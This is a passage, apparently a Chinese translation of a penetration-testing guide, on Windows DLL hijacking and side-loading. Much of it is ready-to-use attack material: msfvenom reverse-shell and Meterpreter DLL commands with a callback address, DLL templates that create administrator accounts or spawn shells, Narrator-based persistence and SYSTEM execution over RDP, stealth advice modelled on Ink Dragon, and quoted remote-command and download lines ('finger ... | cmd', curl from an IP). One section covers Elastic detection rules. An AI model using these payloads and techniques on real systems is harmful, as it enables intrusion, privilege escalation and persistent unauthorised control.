有关如何利用 DLL 劫持，在可写的**系统路径文件夹**中**提升权限**的完整指南，请参阅：


{{#ref}}
writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

### <span class="translation-source-anchor" id="automated-tools"></span>自动化工具

[**Winpeas** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)会检查你是否对系统 PATH 中的任何文件夹具有写入权限。\
其他可用于发现此漏洞的实用自动化工具包括**PowerSploit 函数**：_Find-ProcessDLLHijack_、_Find-PathDLLHijack_ 和 _Write-HijackDll._

### <span class="translation-source-anchor" id="example"></span>示例

如果你发现了可利用的情形，成功利用它的关键之一是**创建一个 DLL，使其至少导出可执行文件将从中导入的所有函数**。无论如何，请注意，DLL 劫持可用于[从中等完整性级别提升到高完整性级别 **（绕过 UAC）**](../../authentication-credentials-uac-and-efs/index.html#uac)，也可用于从[ **高完整性级别提升到 SYSTEM**](../index.html#from-high-integrity-to-system)。你可以在这篇专注于 DLL 劫持执行的研究中找到**如何创建有效 DLL**的示例：[**https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows**](https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows)。\
此外，在**下一节**中，你可以找到一些**基础 DLL 代码**，可用作**模板**，或用于创建**导出非必需函数的 DLL**。

## <span class="translation-source-anchor" id="creating-and-compiling-dlls"></span>**创建和编译 DLL**

### <span class="translation-source-anchor" id="dll-proxifying"></span>**DLL 代理**

基本上，**DLL 代理**是一种 DLL，能够在加载时**执行你的恶意代码**，同时还能像**预期的那样** **公开**并**运行**， 方法是**将所有调用转发给真实库**。

使用工具[**DLLirant**](https://github.com/redteamsocietegenerale/DLLirant)或[**Spartacus**](https://github.com/Accenture/Spartacus)，你可以**指定一个可执行文件并选择要** 代理的库，并**生成代理 DLL**；或者**指定 DLL**并**生成代理 DLL**。

### **Meterpreter**

**获取反向 shell（x64）：**

```bash
msfvenom -p windows/x64/shell/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**获取 Meterpreter（x86）：**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**创建用户（x86，我没找到 x64 版本）：**

```bash
msfvenom -p windows/adduser USER=privesc PASS=Attacker@123 -f dll -o msf.dll
```

### <span class="translation-source-anchor" id="your-own"></span>你自己的

在许多情况下，你编译的 DLL 必须**导出受害进程导入的每个函数**。如果缺少必需的导出函数，二进制文件就无法解析该函数，利用也会失败。

<details>
<summary>C DLL 模板（Win10）</summary>

```c
// Tested in Win10
// i686-w64-mingw32-g++ dll.c -lws2_32 -o srrstr.dll -shared
#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    switch(dwReason){
        case DLL_PROCESS_ATTACH:
            system("whoami > C:\\users\\username\\whoami.txt");
            WinExec("calc.exe", 0); //This doesn't accept redirections like system
            break;
        case DLL_PROCESS_DETACH:
            break;
        case DLL_THREAD_ATTACH:
            break;
        case DLL_THREAD_DETACH:
            break;
    }
    return TRUE;
}
```

</details>

```c
// For x64 compile with: x86_64-w64-mingw32-gcc windows_dll.c -shared -o output.dll
// For x86 compile with: i686-w64-mingw32-gcc windows_dll.c -shared -o output.dll

#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        system("cmd.exe /k net localgroup administrators user /add");
        ExitProcess(0);
    }
    return TRUE;
}
```

<details>
<summary>创建用户的 C++ DLL 示例</summary>

```c
//x86_64-w64-mingw32-g++ -c -DBUILDING_EXAMPLE_DLL main.cpp
//x86_64-w64-mingw32-g++ -shared -o main.dll main.o -Wl,--out-implib,main.a

#include <windows.h>

int owned()
{
  WinExec("cmd.exe /c net user cybervaca Password01 ; net localgroup administrators cybervaca /add", 0);
  exit(0);
  return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL,DWORD fdwReason, LPVOID lpvReserved)
{
  owned();
  return 0;
}
```

</details>

<details>
<summary>带线程入口的替代 C DLL</summary>

```c
//Another possible DLL
// i686-w64-mingw32-gcc windows_dll.c -shared -lws2_32 -o output.dll

#include<windows.h>
#include<stdlib.h>
#include<stdio.h>

void Entry (){ //Default function that is executed when the DLL is loaded
    system("cmd");
}

BOOL APIENTRY DllMain (HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call){
        case DLL_PROCESS_ATTACH:
            CreateThread(0,0, (LPTHREAD_START_ROUTINE)Entry,0,0,0);
            break;
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DEATCH:
            break;
    }
    return TRUE;
}
```

</details>

### <span class="translation-source-anchor" id="nativeaot-dll-with-export-triggered-initialization"></span>由导出函数触发初始化的 NativeAOT DLL

自包含的 **.NET NativeAOT 共享库**可用作植入的原生 DLL，无需实现显式的`DllMain`。使用`[UnmanagedCallersOnly(EntryPoint = "...")]`导出静态 C# 方法；当原生宿主调用这些由编译器生成的入口点之一时，NativeAOT 会初始化模块，并在导出的 C# 方法体运行前执行`[ModuleInitializer]`方法。输出无需单独安装 .NET 运行时。<sup>[[26]](#references)[[27]](#references)[[28]](#references)[[29]](#references)</sup>

DLL 仍需提供所选宿主实际调用的**导出名称和 ABI 兼容签名**。最简存根可能足以触发初始化，但缺少导出函数可能导致加载失败，而签名不正确则可能破坏调用。枚举宿主导入项，并使用`dumpbin /exports payload.dll`验证结果，然后再将输出文件重命名为宿主所需的依赖项名称。<sup>[[26]](#references)[[28]](#references)</sup>

<details>
<summary>最简 NativeAOT 导出 DLL</summary>

```csharp
using System;
using System.IO;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;

internal static class Bootstrap
{
    [ModuleInitializer]
    internal static void Start()
    {
        File.WriteAllText(Path.Combine(Path.GetTempPath(), "nativeaot-sideload.txt"),
                          Environment.ProcessPath ?? "loaded");
    }
}

public static class Exports
{
    [UnmanagedCallersOnly(EntryPoint = "LoadLibraryShim")]
    public static nint LoadLibraryShim() => 0;
}
```

</details>

将项目配置为独立的 Windows 原生共享库：<sup>[[26]](#references)[[27]](#references)</sup>

```xml
<PropertyGroup>
  <TargetFramework>net7.0</TargetFramework>
  <PublishAot>true</PublishAot>
  <NativeLib>Shared</NativeLib>
  <SelfContained>true</SelfContained>
  <RuntimeIdentifier>win-x64</RuntimeIdentifier>
</PropertyGroup>
```

```powershell
dotnet publish .\SideloadPoc.csproj -c Release -r win-x64
dumpbin /exports .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll
Copy-Item .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll .\<expected-name>.dll
```

将重命名后的 DLL 放在复制来的易受攻击可执行文件旁边，并通过会调用兼容导出的代码路径启动宿主程序。这种初始化程序方案避免直接在 `DllMain` 中执行复杂操作，但侧载的前提条件没有变化：加载器必须按名称解析依赖项，选择应用程序目录， 且不能优先通过 KnownDLLs、已加载模块、SxS 重定向或受限的 `LOAD_LIBRARY_SEARCH_*` 标志来满足该依赖项。<sup>[[26]](#references)[[30]](#references)</sup>

常规原生模板请参阅 [Windows C 载荷](../windows-c-payloads.md)。侧载的第一阶段随后可以执行[进程空洞化](../../../reversing/common-api-used-in-malware.md#process-hollowing-aka-runpe)，但那是独立的注入技术，并非 DLL 解析的一部分。

## <span class="translation-source-anchor" id="detection-dll-masquerading-library-loads"></span>检测：DLL 伪装库加载

当加载的文件并非 Microsoft 签名，且其文件名与 Elastic 缓存的 Windows/系统 DLL 名称清单冲突时，Elastic Defend 9.5.0 会使用 `dll.Ext.defense_evasions: "DLL Hijack: Masquerading"` 丰富库加载事件。这样一来，文件名清单、系统位置和签名分析都由端点传感器处理；核心 EQL 因此可以简化为：<sup>[[26]](#references)</sup>

```text
library where host.os.type == "windows" and event.action == "load" and
  dll.Ext.defense_evasions : "DLL Hijack: Masquerading"
```

应将此丰富字段视为高价值的调查切入点，而不是单独的定论。如果已签名的宿主程序从自身的**用户可写**目录加载 DLL，该 DLL 未签名或不受信任，且 `dll.Ext.relative_file_creation_time` 显示它是在加载前不久创建的，则可提高判断置信度。将排除规则限定为准确的发布者 + 宿主进程 + 安装路径；不要因为 DLL 名称冲突就全局抑制，因为合法的安装程序和应用程序也可能携带名称类似系统 DLL 的私有库。<sup>[[26]](#references)</sup>

对于没有此丰富字段的传感器，可通过关联冲突的 DLL 名称、非系统加载路径、缺少或不受信任的 Microsoft 签名，以及较短的文件创建至加载间隔，来近似实现该行为。这需要维护 DLL 名称清单，并为 `%SystemRoot%\\System32`、`SysWOW64`、`WinSxS` 和其他获准的部署路径设置范围严格的排除规则。<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="case-study-narrator-onecore-tts-localization-dll-hijack-accessibilityats"></span>案例研究：讲述人 OneCore TTS 本地化 DLL 劫持（辅助功能/辅助技术）

Windows Narrator.exe 启动时仍会探测一个可预测的、特定语言的本地化 DLL；该 DLL 可被劫持以执行任意代码并实现持久化。<sup>[[7]](#references)</sup>

关键信息
- 探测路径（当前版本）：`%windir%\System32\speech_onecore\engines\tts\msttsloc_onecoreenus.dll`（EN-US）。
- 旧版路径（较早版本）：`%windir%\System32\speech\engine\tts\msttslocenus.dll`。
- 如果 OneCore 路径下存在攻击者控制且可写的 DLL，系统就会加载它并执行 `DllMain(DLL_PROCESS_ATTACH)`。无需导出函数。

使用 Procmon 进行发现
- 筛选条件：`Process Name is Narrator.exe`，且 `Operation is Load Image` 或 `CreateFile`。
- 启动 Narrator，观察对上述路径的加载尝试。

最小化 DLL
```c
// Build as msttsloc_onecoreenus.dll and place in the OneCore TTS path
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    // Optional OPSEC: DisableThreadLibraryCalls(h);
    // Suspend/quiet Narrator main thread, then run payload
    // (see PoC for implementation details)
  }
  return TRUE;
}
```

OPSEC 静默
- 天真的劫持会触发 UI 朗读/高亮。若要保持静默，请在附加时枚举 Narrator 线程，打开主线程（`OpenThread(THREAD_SUSPEND_RESUME)`）并对其调用 `SuspendThread`；然后在你自己的线程中继续执行。完整代码请参见 PoC。<sup>[[8]](#references)</sup>

通过辅助功能配置触发并实现持久化
- 用户上下文（HKCU）：`reg add "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Winlogon/SYSTEM（HKLM）：`reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- 完成上述配置后，启动 Narrator 即会加载植入的 DLL。在安全桌面（登录屏幕）上，按 CTRL+WIN+ENTER 启动 Narrator；你的 DLL 将以 SYSTEM 身份在安全桌面上执行。

通过 RDP 触发 SYSTEM 执行（横向移动）
- 允许经典 RDP 安全层：`reg add "HKLM\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v SecurityLayer /t REG_DWORD /d 0 /f`
- 通过 RDP 连接到主机，在登录屏幕上按 CTRL+WIN+ENTER 启动 Narrator；你的 DLL 将以 SYSTEM 身份在安全桌面上执行。
- RDP 会话关闭后，执行即停止——请及时注入/迁移。

自带辅助功能（BYOA）
- 你可以克隆内置辅助功能工具（AT）的注册表项（例如 CursorIndicator），将其修改为指向任意二进制文件/DLL，然后导入，并将 `configuration` 设置为该 AT 名称。这样即可通过辅助功能框架代理执行任意代码。

备注
- 在 `%windir%\System32` 下写入文件并更改 HKLM 值需要管理员权限。
- 所有载荷逻辑都可以放在 `DLL_PROCESS_ATTACH` 中；无需导出函数。

## <span class="translation-source-anchor" id="case-study-cve-2025-1729---privilege-escalation-using-tpqmassistantexe"></span>案例研究：CVE-2025-1729——利用 TPQMAssistant.exe 提权

本案例展示了 Lenovo TrackPoint Quick Menu（`TPQMAssistant.exe`）中的**幽灵 DLL 劫持**，其编号为 **CVE-2025-1729**。<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="vulnerability-details"></span>漏洞详情

- **组件**：`TPQMAssistant.exe`，位于 `C:\ProgramData\Lenovo\TPQM\Assistant\`。
- **计划任务**：`Lenovo\TrackPointQuickMenu\Schedule\ActivationDailyScheduleTask`每天上午 9:30 以已登录用户的上下文运行。
- **目录权限**：`CREATOR OWNER` 可写，因此本地用户可以放入任意文件。
- **DLL 搜索行为**：首先尝试从工作目录加载 `hostfxr.dll`，若文件缺失则记录“NAME NOT FOUND”，这表明会优先搜索本地目录。

### <span class="translation-source-anchor" id="exploit-implementation"></span>漏洞利用实现

攻击者可以在同一目录中放置恶意的 `hostfxr.dll` 存根，利用 DLL 缺失问题，以用户身份执行代码：

```c
#include <windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        // Payload: display a message box (proof-of-concept)
        MessageBoxA(NULL, "DLL Hijacked!", "TPQM", MB_OK);
    }
    return TRUE;
}
```

### <span class="translation-source-anchor" id="attack-flow"></span>攻击流程

1. 作为标准用户，将 `hostfxr.dll` 放入 `C:\ProgramData\Lenovo\TPQM\Assistant\`。
2. 等待计划任务在上午 9:30 以当前用户的身份运行。
3. 如果任务执行时有管理员登录，恶意 DLL 就会在管理员会话中以中等完整性级别运行。
4. 结合使用标准 UAC 绕过技术，从中等完整性级别提升至 SYSTEM 权限。

## <span class="translation-source-anchor" id="case-study-msi-customaction-dropper--dll-side-loading-via-signed-host-wsc_proxyexe"></span>案例研究：MSI CustomAction 投放器 + 通过签名宿主进行 DLL 侧加载（wsc_proxy.exe）

威胁行为者经常将基于 MSI 的投放器与 DLL 侧加载结合起来，在受信任的签名进程下执行有效载荷。<sup>[[10]](#references)</sup>

攻击链概览
- 用户下载 MSI。图形界面安装期间，CustomAction 会静默运行（例如 LaunchApplication 或 VBScript 操作），并从嵌入资源中重建下一阶段。
- 投放器会将合法的签名 EXE 和恶意 DLL 写入同一目录（示例组合：Avast 签名的 wsc_proxy.exe + 攻击者控制的 wsc.dll）。
- 启动签名 EXE 时，Windows DLL 搜索顺序会优先从工作目录加载 wsc.dll，从而在签名父进程下执行攻击者代码（ATT&CK T1574.001）。

MSI 分析（需要查找的内容）
- CustomAction 表：
  - 查找运行可执行文件或 VBScript 的条目。可疑模式示例：LaunchApplication 在后台执行嵌入文件。
  - 在 Orca（Microsoft Orca.exe）中检查 CustomAction、InstallExecuteSequence 和 Binary 表。
- MSI CAB 中嵌入或拆分的有效载荷：
  - 管理方式提取：msiexec /a package.msi /qb TARGETDIR=C:\out
  - 或者使用 lessmsi：lessmsi x package.msi C:\out
  - 查找多个较小的片段，它们会由 VBScript CustomAction 拼接并解密。常见流程：

```vb
' VBScript CustomAction (high level)
' 1) Read multiple fragment files from the embedded CAB (e.g., f0.bin, f1.bin, ...)
' 2) Concatenate with ADODB.Stream or FileSystemObject
' 3) Decrypt using a hardcoded password/key
' 4) Write reconstructed PE(s) to disk (e.g., wsc_proxy.exe and wsc.dll)
```

使用 wsc_proxy.exe 进行实际侧加载
- 将以下两个文件放在同一文件夹中：
  - wsc_proxy.exe：合法的签名宿主（Avast）。该进程会尝试从其所在目录按名称加载 wsc.dll。
  - wsc.dll：攻击者的 DLL。如果不需要特定导出函数，DllMain 就足够；否则，构建代理 DLL，将所需导出转发给正版库，同时在 DllMain 中运行有效载荷。
- 构建最简 DLL 有效载荷：

```c
// x64: x86_64-w64-mingw32-gcc payload.c -shared -o wsc.dll
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    WinExec("cmd.exe /c whoami > %TEMP%\\wsc_sideload.txt", SW_HIDE);
  }
  return TRUE;
}
```

- 如果有导出函数要求，可使用代理框架（例如 DLLirant/Spartacus）生成转发 DLL，同时执行你的有效载荷。

- 此技术依赖宿主二进制文件进行 DLL 名称解析。如果宿主使用绝对路径或安全加载标志（例如 LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories），劫持可能会失败。
- KnownDLLs、SxS 和转发导出可能影响优先级，因此选择宿主二进制文件和导出集时必须加以考虑。

## <span class="translation-source-anchor" id="signed-triads--encrypted-payloads-shadowpad-case-study"></span>签名三件套 + 加密载荷（ShadowPad 案例研究）

Check Point 描述了 Ink Dragon 如何利用一个**三文件组合**部署 ShadowPad，在伪装成合法软件的同时，将核心载荷加密后存储在磁盘上：<sup>[[12]](#references)</sup>

1. **已签名的宿主 EXE** – 滥用 AMD、Realtek 或 NVIDIA 等厂商的程序（`vncutil64.exe`、`ApplicationLogs.exe`、`msedge_proxyLog.exe`）。攻击者会将可执行文件重命名，使其看起来像 Windows 二进制文件（例如 `conhost.exe`），但 Authenticode 签名仍然有效。
2. **恶意加载器 DLL** – 以预期名称放置在 EXE 旁边（`vncutil64loc.dll`、`atiadlxy.dll`、`msedge_proxyLogLOC.dll`）。该 DLL 通常是经 ScatterBrain 框架混淆的 MFC 二进制文件；它唯一的任务是定位加密数据块、解密并以反射方式映射 ShadowPad。
3. **加密载荷数据块** – 通常以 `<name>.tmp` 的形式存储在同一目录中。将解密后的载荷映射到内存后，加载器会删除 TMP 文件以销毁取证证据。

攻击手法说明：

* 重命名已签名的 EXE（同时在 PE 标头中保留原始的 `OriginalFileName`），可以让它伪装成 Windows 二进制文件，同时保留厂商签名。因此，可以仿效 Ink Dragon 的做法，投放外观像 `conhost.exe`、实则为 AMD/NVIDIA 实用程序的二进制文件。
* 由于可执行文件仍受信任，大多数允许列表控制只需应对放在其旁边的恶意 DLL。重点定制加载器 DLL；已签名的父程序通常可以原样运行。
* ShadowPad 解密器要求 TMP 数据块位于加载器旁边且可写，以便在映射后将文件内容清零。在载荷加载完成前，保持目录可写；载荷进入内存后，为了行动安全（OPSEC），可以安全地删除 TMP 文件。

## <span class="translation-source-anchor" id="payload-embedded-in-a-modified-side-loading-host"></span>嵌入在经过修改的侧加载宿主中的载荷

与使用单独加密 Blob 的侧加载布局不同，此变体会将 XOR 加密的 shellcode **存储在经过修改的宿主可执行文件中**。可执行文件侧加载相邻的加载器 DLL 时，DLL 会读取并解密嵌入的阶段，然后在内存中运行它。两个文件缺一不可：用未经修改的副本替换经过修改的可执行文件会移除嵌入的阶段。不要假定宿主仍保留原始签名或哈希。<sup>[[37]](#references)</sup>

## <span class="translation-source-anchor" id="lolbas-stager--staged-archive-sideloading-chain-finger--tarcurl--wmi"></span>LOLBAS 引导程序 + 暂存归档旁加载链（finger → tar/curl → WMI）

操作者将 DLL 旁加载与 LOLBAS 结合，使磁盘上唯一的自定义文件成为放在受信任 EXE 旁边的恶意 DLL：<sup>[[1]](#references)</sup>

- **远程命令加载器（Finger）：** 隐藏运行的 PowerShell 会启动 `cmd.exe /c`，从 Finger 服务器获取命令，并通过管道将其传给 `cmd`：

  ```powershell
  powershell.exe Start-Process cmd -ArgumentList '/c finger Galo@91.193.19.108 | cmd' -WindowStyle Hidden
  ```
  - `finger user@host` 获取 TCP/79 文本；`| cmd` 执行服务器响应，让操作者能够在服务器端轮换第二阶段内容。

- **内置下载/解压：** 使用无害扩展名下载归档文件，解压后将旁加载目标和 DLL 暂存到随机的 `%LocalAppData%` 文件夹下：

  ```powershell
  $base = "$Env:LocalAppData"; $dir = Join-Path $base (Get-Random); curl -s -L -o "$dir.pdf" 79.141.172.212/tcp; mkdir "$dir"; tar -xf "$dir.pdf" -C "$dir"; $exe = "$dir\intelbq.exe"
  ```
  - `curl -s -L` 隐藏进度信息并跟随重定向；`tar -xf` 使用 Windows 内置的 tar。

- **WMI/CIM 启动：** 通过 WMI 启动 EXE，使遥测记录显示该进程由 CIM 创建，同时加载同目录下的 DLL：

  ```powershell
  Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = "`"$exe`""}
  ```
  - 适用于倾向加载本地 DLL 的二进制文件（例如 `intelbq.exe`、`nearby_share.exe`）；载荷（例如 Remcos）会以受信任的名称运行。

- **狩猎：** 当 `/p`、`/m` 和 `/c` 同时出现时，对 `forfiles` 发出警报；除管理员脚本外，这种情况并不常见。


## <span class="translation-source-anchor" id="case-study-nsis-dropper--bitdefender-submission-wizard-sideload-chrysalis"></span>案例研究：NSIS 投放器 + Bitdefender Submission Wizard 旁加载（Chrysalis）

近期一次 Lotus Blossom 入侵滥用了受信任的更新链，投放了一个 NSIS 打包的投放器，该程序会暂存 DLL 旁加载组件以及完全驻留内存的载荷。<sup>[[13]](#references)</sup>

攻击手法流程
- `update.exe`（NSIS）会创建 `%AppData%\Bluetooth`，将其标记为**隐藏**，然后投放经过重命名的 Bitdefender Submission Wizard `BluetoothService.exe`、恶意文件 `log.dll` 和加密数据块 `BluetoothService`，最后启动该 EXE。
- 宿主 EXE 导入 `log.dll` 并调用 `LogInit`/`LogWrite`。`LogInit` 使用 mmap 加载 blob；`LogWrite` 使用基于自定义 LCG 的流进行解密（常量为 **0x19660D** / **0x3C6EF35F**，密钥材料由先前的哈希派生）， 用明文 shellcode 覆盖缓冲区，释放临时数据，然后跳转到其中执行。
- 为避免使用 IAT，加载器通过对导出名称进行哈希来解析 API：先使用 **FNV-1a 基值 0x811C9DC5 + 素数 0x1000193**，再应用 Murmur 风格的雪崩混合（**0x85EBCA6B**），并与加盐后的目标哈希进行比较。

主 shellcode（Chrysalis）
- 对类似 PE 的主模块执行解密：使用密钥 `gQ2JR&9;`，经过五轮重复的加法/XOR/减法运算；随后动态加载 `Kernel32.dll` → `GetProcAddress`，完成导入解析。
- 运行时通过逐字符的位旋转/XOR 变换重建 DLL 名称字符串，然后加载 `oleaut32`、`advapi32`、`shlwapi`、`user32`、`wininet`、`ole32`、`shell32`。
- 使用第二个解析器遍历 **PEB → InMemoryOrderModuleList**，以 4 字节为块解析每个导出表，并执行 Murmur 风格的混合；只有在未找到哈希时才回退到 `GetProcAddress`。

内嵌配置与 C2
- 配置存放在被投放的 `BluetoothService` 文件中，位于 **偏移 0x30808**（大小 **0x980**），并使用密钥 `qwhvb^435h&*7` 进行 RC4 解密，从而揭示 C2 URL 和 User-Agent。
- 信标会构建以点分隔的主机特征信息，添加前缀标签 `4Q`，然后使用密钥 `vAuig34%^325hGV` 进行 RC4 加密，再通过 HTTPS 调用 `HttpSendRequestA`。响应会经过 RC4 解密，并通过标签分支进行分派（`4T` shell、`4V` 进程执行、`4W/4X` 文件写入、`4Y` 读取/窃取数据、`4\\` 卸载、`4` 驱动器/文件枚举及分块传输分支）。
- 执行模式由命令行参数控制：无参数 = 安装持久化机制（服务/Run 键），并指向 `-i`；`-i` 会以 `-k` 重新启动自身；`-k` 跳过安装并运行载荷。

观察到的另一种加载器
- 同一次入侵还投放了 Tiny C Compiler，并从 `C:\ProgramData\USOShared\` 执行 `svchost.exe -nostdlib -run conf.c`，同时在其旁边放置了 `libtcc.dll`。攻击者提供的 C 源代码内嵌 shellcode，经过编译后直接在内存中运行，不会在磁盘上生成 PE 文件。复现方法：

```cmd
C:\ProgramData\USOShared\tcc.exe -nostdlib -run conf.c
```

- 这个基于 TCC 的编译并运行阶段会在运行时导入 `Wininet.dll`，并从硬编码的 URL 获取第二阶段 shellcode，从而形成一种灵活的加载器，可伪装成编译器运行。

## <span class="translation-source-anchor" id="signed-host-sideloading-with-export-proxying--host-thread-parking"></span>使用签名宿主进行侧加载：导出代理转发 + 宿主线程挂起

某些 DLL 侧加载链会加入**稳定性处理**，使合法宿主能够存活足够长的时间，以便顺利加载后续阶段，而不是在恶意 DLL 加载后崩溃。<sup>[[11]](#references)</sup>

观察到的模式
- 将受信任的 EXE 与恶意 DLL 放在同一目录中，并为 DLL 使用预期的依赖项名称，例如 `version.dll`。
- 恶意 DLL 会将**所有预期导出函数代理**回真正的系统 DLL（例如 `%SystemRoot%\\System32\\version.dll`），从而确保导入解析仍然成功，宿主进程也能继续工作。
- 加载后，恶意 DLL 会**修补宿主入口点**，使主线程进入无限循环，反复调用 `Sleep`，而不是退出或运行会终止进程的代码路径。
- 新线程负责执行真正的恶意操作：解密下一阶段 DLL 的名称或路径（常用 RC4/XOR），然后通过 `LoadLibrary` 加载它。

为何这很重要
- 常规 DLL 代理转发可以保持 API 兼容性，但无法保证宿主存活足够长，以便后续阶段运行。
- 让主线程停留在 `Sleep(INFINITE)` 中，是一种简单的方法，可在加载器于工作线程中执行解密、暂存或网络引导时，让已签名进程保持驻留。
- 如果有趣的行为发生在宿主入口点被修补且辅助线程启动之后，那么只搜寻可疑的 `DllMain` 就会漏掉这种模式。

最简工作流程
1. 复制已签名的宿主 EXE，并确定它从本地目录解析加载的 DLL。
2. 构建一个代理 DLL，导出相同的函数并将其转发到合法 DLL。
3. 在 `DllMain(DLL_PROCESS_ATTACH)` 中创建一个工作线程。
4. 从该线程修补宿主入口点或主线程启动例程，使其循环调用 `Sleep`。
5. 解密下一阶段 DLL 的名称/配置，并调用 `LoadLibrary` 或手动映射载荷。

防御分析切入点
- 已签名进程从自身应用程序目录而非 `System32` 加载 `version.dll` 或类似的常见库。
- 映像加载后不久，进程入口点处出现内存补丁，尤其是跳转/调用被重定向到 `Sleep`/`SleepEx` 的情况。
- 代理 DLL 创建的线程会立即对名称已解密的第二个 DLL 调用 `LoadLibrary`。
- 完整导出代理 DLL 被放置在供应商可执行文件旁边，且位于可写暂存目录中，例如 `ProgramData`、`%TEMP%` 或解包后的归档路径。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Red Canary – 情报洞察：2026 年 1 月](https://redcanary.com/blog/threat-intelligence/intelligence-insights-january-2026/)
- [2] [CVE-2025-1729 - 使用 TPQMAssistant.exe 提权](https://trustedsec.com/blog/cve-2025-1729-privilege-escalation-using-tpqmassistant-exe)
- [3] [微软商店 - TPQM Assistant UWP](https://apps.microsoft.com/detail/9mz08jf4t3ng)
- [4] [Pranay Bafna – TCAPT：DLL 劫持](https://medium.com/@pranaybafna/tcapt-dll-hijacking-888d181ede8e)
- [5] [cocomelonc – Windows 中的 DLL 劫持：简单的 C 示例](https://cocomelonc.github.io/pentest/2021/09/24/dll-hijacking-1.html)
- [6] [Check Point Research – Nimbus Manticore 部署针对欧洲的新型恶意软件](https://research.checkpoint.com/2025/nimbus-manticore-deploys-new-malware-targeting-europe/)
- [7] [TrustedSec – Hack-cessibility：当 DLL 劫持遇上 Windows 助手](https://trustedsec.com/blog/hack-cessibility-when-dll-hijacks-meet-windows-helpers)
- [8] [概念验证 – api0cradle/Narrator-dll](https://github.com/api0cradle/Narrator-dll)
- [9] [Sysinternals 进程监视器](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [10] [Unit 42 – 数字分身：分发 Gh0st RAT 的演变中冒充攻击活动剖析](https://unit42.paloaltonetworks.com/impersonation-campaigns-deliver-gh0st-rat/)
- [11] [Unit 42 – 利益交汇：针对东南亚某政府的威胁集群分析](https://unit42.paloaltonetworks.com/espionage-campaigns-target-se-asian-government-org/)
- [12] [Check Point Research – 深入 Ink Dragon：揭示中继网络与隐秘攻击行动的内部运作](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [13] [Rapid7 – Chrysalis 后门：深入解析 Lotus Blossom 的工具包](https://www.rapid7.com/blog/post/tr-chrysalis-backdoor-dive-into-lotus-blossoms-toolkit)
- [14] [0xdf – HTB Bruno ZipSlip → DLL 劫持链](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [15] [Unit 42 – 追踪伊朗 APT 组织 Screening Serpens 的 2026 年间谍活动](https://unit42.paloaltonetworks.com/tracking-iran-apt-screening-serpens/)
- [16] [Microsoft Learn – `<appDomainManagerAssembly>` 元素](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagerassembly-element)
- [17] [Microsoft Learn – `<appDomainManagerType>` 元素](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagertype-element)
- [18] [Microsoft Learn – `<probing>` 元素](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/probing-element)
- [19] [Microsoft Learn – `<bypassTrustedAppStrongNames>` 元素](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/bypasstrustedappstrongnames-element)
- [20] [Microsoft Learn – `<publisherPolicy>` 元素](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/publisherpolicy-element)
- [21] [Microsoft Learn – `<requiredRuntime>` 元素](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/startup/requiredruntime-element)
- [22] [Check Point Research – 迅猛行动：伊朗冲突期间的 Nimbus Manticore 行动](https://research.checkpoint.com/2026/fast-and-furious-nimbus-manticore-operations-during-the-iranian-conflict/)
- [23] [Microsoft Learn – 任务操作](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-actions)
- [24] [MITRE ATT&CK – T1574.014 AppDomainManager](https://attack.mitre.org/techniques/T1574/014/)
- [25] [Unit 42 – CL-STA-1062 瞄准东南亚各国政府和关键基础设施](https://unit42.paloaltonetworks.com/cl-sta-1062-tinyrct-backdoor/)
- [26] [Elastic Security Labs – 使用 Elastic Defend 9.5.0 重建并检测 Windows DLL 搜索顺序劫持](https://www.elastic.co/security-labs/threat-command/dll-search-order-hijacking-elastic-defend)
- [27] [Microsoft Learn – 使用 Native AOT 构建本机库](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/libraries)
- [28] [Microsoft Learn – 使用 Native AOT 导出本机函数](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/interop#native-exports)
